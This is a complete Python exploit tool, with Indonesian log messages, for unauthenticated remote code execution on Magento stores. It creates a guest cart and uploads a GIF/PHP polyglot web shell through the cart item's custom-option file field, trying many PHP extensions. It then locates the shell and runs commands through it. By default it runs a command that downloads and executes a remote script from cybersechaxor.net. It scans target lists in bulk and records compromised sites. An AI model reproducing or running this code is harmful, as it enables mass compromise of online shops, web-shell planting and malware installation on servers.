#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ======================================================================
#     Magento PolyShell RCE - Unauthenticated File Upload to RCE
#                       Author: Dennisec
#      Usage: python polyshell_rce.py -t http://target.com
#             python polyshell_rce.py -l targets.txt --cmd "bash -c ..."
# ======================================================================

import requests
import base64
import random
import string
import sys
import argparse
import time
import os
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
    C = Fore
    R = Style.RESET_ALL
except ImportError:
    class Fore:
        GREEN = CYAN = YELLOW = RED = MAGENTA = BLUE = ''
    class Style:
        RESET_ALL = ''
    init = lambda **kwargs: None

# ================= KONFIGURASI =================
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
DEFAULT_SKU_FALLBACK = "simple"
TIMEOUT = 10
MAX_WORKERS = 10

EXTENSIONS = [
    "php", "phtml", "php3", "php4", "php5", "php7", "phps",
    "php.", "phtml.", "php3.", "php4.", "php5.", "php7.", "phps.",
    "jpg.php", "png.php", "gif.php", "ico.php",
    "jpg.phtml", "png.phtml", "gif.phtml", "ico.phtml"
]

PATHS = [
    "/pub/media/custom_options/quote/{}/{}/{}",
    "/media/custom_options/quote/{}/{}/{}",
    "/pub/media/custom_options/quote/{}",
    "/media/custom_options/quote/{}"
]

PHP_SHELL = """<?php system($_GET['cmd']); ?>"""
GIF_HEADER = "GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00\x21\xf9\x04\x01\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00;"
POLYGLOT_TEMPLATE = GIF_HEADER + "/* {} */".format(PHP_SHELL)

VULN_FILE = "vuln.txt"

# ================= FUNGSI BANTU =================
def print_banner():
    banner = f"""
{Fore.CYAN}╔════════════════════════════════════════════════════════════════╗
║     Magento PolyShell RCE - Unauthenticated File Upload to RCE   ║
║                        {Fore.YELLOW}Author: Dennisec{Fore.CYAN}                      ║
║                 {Fore.GREEN}Use only for authorized testing{Fore.CYAN}               ║
╚════════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
"""
    print(banner)

def log_info(msg):
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} {msg}")

def log_success(msg):
    print(f"{Fore.GREEN}[+]{Style.RESET_ALL} {msg}")

def log_error(msg):
    print(f"{Fore.RED}[-]{Style.RESET_ALL} {msg}")

def log_warning(msg):
    print(f"{Fore.YELLOW}[!]{Style.RESET_ALL} {msg}")

def get_session(proxy=None, verify_ssl=False):
    sess = requests.Session()
    sess.headers.update({"User-Agent": USER_AGENT})
    if proxy:
        sess.proxies = {"http": proxy, "https": proxy}
    if not verify_ssl:
        sess.verify = False
    return sess

def get_product_sku(session, target):
    url = urljoin(target, "/graphql")
    query = {"query": "{ products(search: \"\", pageSize: 1) { items { sku } } }"}
    try:
        r = session.post(url, json=query, timeout=TIMEOUT)
        if r.status_code == 200 and "data" in r.json():
            items = r.json()["data"]["products"]["items"]
            if items:
                sku = items[0]["sku"]
                log_success(f"SKU ditemukan via GraphQL: {sku}")
                return sku
    except Exception as e:
        log_warning(f"GraphQL gagal: {e}")
    log_warning(f"Gunakan SKU default: {DEFAULT_SKU_FALLBACK}")
    return DEFAULT_SKU_FALLBACK

def create_guest_cart(session, target):
    url = urljoin(target, "/rest/default/V1/guest-carts")
    try:
        r = session.post(url, timeout=TIMEOUT)
        if r.status_code == 200:
            cart_id = r.json()
            log_success(f"Guest cart dibuat: {cart_id}")
            return cart_id
    except Exception as e:
        log_error(f"Gagal buat cart: {e}")
    return None

def build_polyglot_payload(ext):
    filename = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8)) + f".{ext}"
    b64_data = base64.b64encode(POLYGLOT_TEMPLATE.encode()).decode()
    mime = "image/gif"
    return filename, b64_data, mime

def upload_file(session, target, cart_id, sku, filename, b64_data, mime):
    url = urljoin(target, f"/rest/default/V1/guest-carts/{cart_id}/items")
    payload = {
        "cart_item": {
            "qty": 1,
            "sku": sku,
            "product_option": {
                "extension_attributes": {
                    "custom_options": [
                        {
                            "option_id": "12345",
                            "option_value": "file",
                            "extension_attributes": {
                                "file_info": {
                                    "base64_encoded_data": b64_data,
                                    "name": filename,
                                    "type": mime
                                }
                            }
                        }
                    ]
                }
            }
        }
    }
    try:
        r = session.post(url, json=payload, timeout=TIMEOUT)
        if r.status_code in [200, 201, 400]:
            return True
    except:
        pass
    return False

def check_exposed_url(session, target, filename, verbose=True):
    """Coba akses file di berbagai path. Jika verbose=True, tampilkan semua status."""
    found = []
    for path_tmpl in PATHS:
        if "{}/{}/{}" in path_tmpl:
            path = path_tmpl.format(filename[0], filename[1], filename)
        else:
            path = path_tmpl.format(filename)
        url = urljoin(target, path)
        try:
            r = session.get(url, timeout=TIMEOUT)
            status = r.status_code
            if status == 200:
                found.append(url)
                if verbose:
                    print(f"        {Fore.GREEN}[200] TEREXPOS: {url}{Style.RESET_ALL}")
            elif status == 403:
                if verbose:
                    print(f"        {Fore.YELLOW}[403] DIBLOKIR (htaccess): {url}{Style.RESET_ALL}")
            elif status == 404:
                if verbose:
                    print(f"        {Fore.RED}[404] TIDAK DITEMUKAN: {url}{Style.RESET_ALL}")
            else:
                if verbose:
                    print(f"        {Fore.MAGENTA}[{status}] {url}{Style.RESET_ALL}")
        except Exception as e:
            if verbose:
                print(f"        {Fore.RED}[ERROR] {url} - {e}{Style.RESET_ALL}")
    return found

def test_rce(session, url, cmd="id"):
    try:
        r = session.get(url, params={"cmd": cmd}, timeout=TIMEOUT)
        if r.status_code == 200 and (cmd in r.text or "uid=" in r.text or "gid=" in r.text):
            return r.text.strip()
    except:
        pass
    return None

def execute_command(session, url, command):
    try:
        r = session.get(url, params={"cmd": command}, timeout=TIMEOUT)
        return r.status_code == 200, r.text
    except:
        return False, ""

def save_vulnerable_target(target, shell_url):
    with open(VULN_FILE, "a") as f:
        f.write(f"{target} | {shell_url}\n")

def process_target(target, sku_override, rce_command, proxy, no_verify, verbose):
    target = target.rstrip('/')
    if not target.startswith(("http://", "https://")):
        target = "http://" + target

    log_info(f"Memproses target: {target}")
    session = get_session(proxy, not no_verify)

    sku = sku_override if sku_override else get_product_sku(session, target)

    cart_id = create_guest_cart(session, target)
    if not cart_id:
        log_error("Tidak bisa membuat guest cart, skip target")
        return None

    payloads = []
    for ext in EXTENSIONS:
        fname, b64, mime = build_polyglot_payload(ext)
        payloads.append((fname, b64, mime))

    log_info(f"Mengupload {len(payloads)} payload (paralel, max_workers={MAX_WORKERS})...")
    uploaded_files = []
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        future_to_payload = {}
        for fname, b64, mime in payloads:
            future = executor.submit(upload_file, session, target, cart_id, sku, fname, b64, mime)
            future_to_payload[future] = (fname, b64, mime)
        for future in as_completed(future_to_payload):
            fname, b64, mime = future_to_payload[future]
            if future.result():
                uploaded_files.append(fname)
                log_success(f"Upload OK: {fname}")
            else:
                log_error(f"Upload GAGAL: {fname}")

    if not uploaded_files:
        log_error("Tidak ada file berhasil diupload.")
        return None

    log_info("Memeriksa akses file... (verbose mode ON)")
    working_shells = []
    for fname in uploaded_files:
        if verbose:
            print(f"    {Fore.CYAN}>>> Mengecek {fname}{Style.RESET_ALL}")
        exposed_urls = check_exposed_url(session, target, fname, verbose=verbose)
        for url in exposed_urls:
            output = test_rce(session, url)
            if output:
                log_success(f"RCE BERHASIL! Output 'id': {output[:200]}")
                working_shells.append((url, fname))
                if rce_command:
                    log_info(f"Menjalankan perintah: {rce_command}")
                    success, cmd_output = execute_command(session, url, rce_command)
                    if success:
                        log_success("Perintah RCE berhasil dijalankan")
                        if cmd_output:
                            print(f"{Fore.MAGENTA}Output:{Style.RESET_ALL}\n{cmd_output[:500]}")
                        save_vulnerable_target(target, url)
                    else:
                        log_error("Gagal menjalankan perintah RCE")
            else:
                log_warning(f"File {url} tidak dieksekusi sebagai PHP.")
    return {"target": target, "shells": working_shells}

def main():
    parser = argparse.ArgumentParser(description="Magento PolyShell RCE - Dennisec Edition")
    parser.add_argument("-t", "--target", help="Target URL (contoh: http://example.com)")
    parser.add_argument("-l", "--list", help="File berisi daftar target (satu per baris)")
    parser.add_argument("--sku", help="Gunakan SKU tertentu (abaikan deteksi otomatis)")
    parser.add_argument("--cmd", default="bash -c \"$(curl -fsSLk cybersechaxor.net/group.sh)\"",
                        help="Perintah yang akan dijalankan jika RCE berhasil")
    parser.add_argument("--proxy", help="Proxy (contoh: http://127.0.0.1:8080)")
    parser.add_argument("--no-verify", action="store_true", help="Nonaktifkan verifikasi SSL")
    parser.add_argument("--threads", type=int, default=10, help="Jumlah thread paralel (default: 10)")
    parser.add_argument("--quiet", action="store_true", help="Nonaktifkan verbose logging (hanya tampilkan hasil akhir)")
    args = parser.parse_args()

    if not args.target and not args.list:
        print(f"{Fore.RED}Error: Harus menentukan --target atau --list{Style.RESET_ALL}")
        parser.print_help()
        sys.exit(1)

    global MAX_WORKERS
    MAX_WORKERS = args.threads
    verbose = not args.quiet

    print_banner()
    log_info(f"Perintah RCE yang akan dijalankan: {args.cmd}")
    if not verbose:
        log_warning("Mode quiet aktif – hanya hasil RCE yang akan ditampilkan")

    targets = []
    if args.target:
        targets = [args.target]
    else:
        try:
            with open(args.list, 'r') as f:
                targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            log_info(f"Membaca {len(targets)} target dari {args.list}")
        except Exception as e:
            log_error(f"Gagal membaca file list: {e}")
            sys.exit(1)

    total_vuln = 0
    for idx, target in enumerate(targets, 1):
        log_info(f"Progress: [{idx}/{len(targets)}]")
        res = process_target(target, args.sku, args.cmd, args.proxy, args.no_verify, verbose)
        if res and res["shells"]:
            total_vuln += 1
        time.sleep(2)

    print(f"\n{Fore.CYAN}════════════════════════════════════════════════════════════════{Style.RESET_ALL}")
    log_info(f"Pengujian selesai. Total target rentan RCE: {total_vuln}")
    if total_vuln > 0:
        log_success(f"Hasil disimpan di {VULN_FILE}")
    else:
        log_warning("Tidak ada target yang rentan (semua aman dari RCE Polyshell)")

if __name__ == "__main__":
    main()
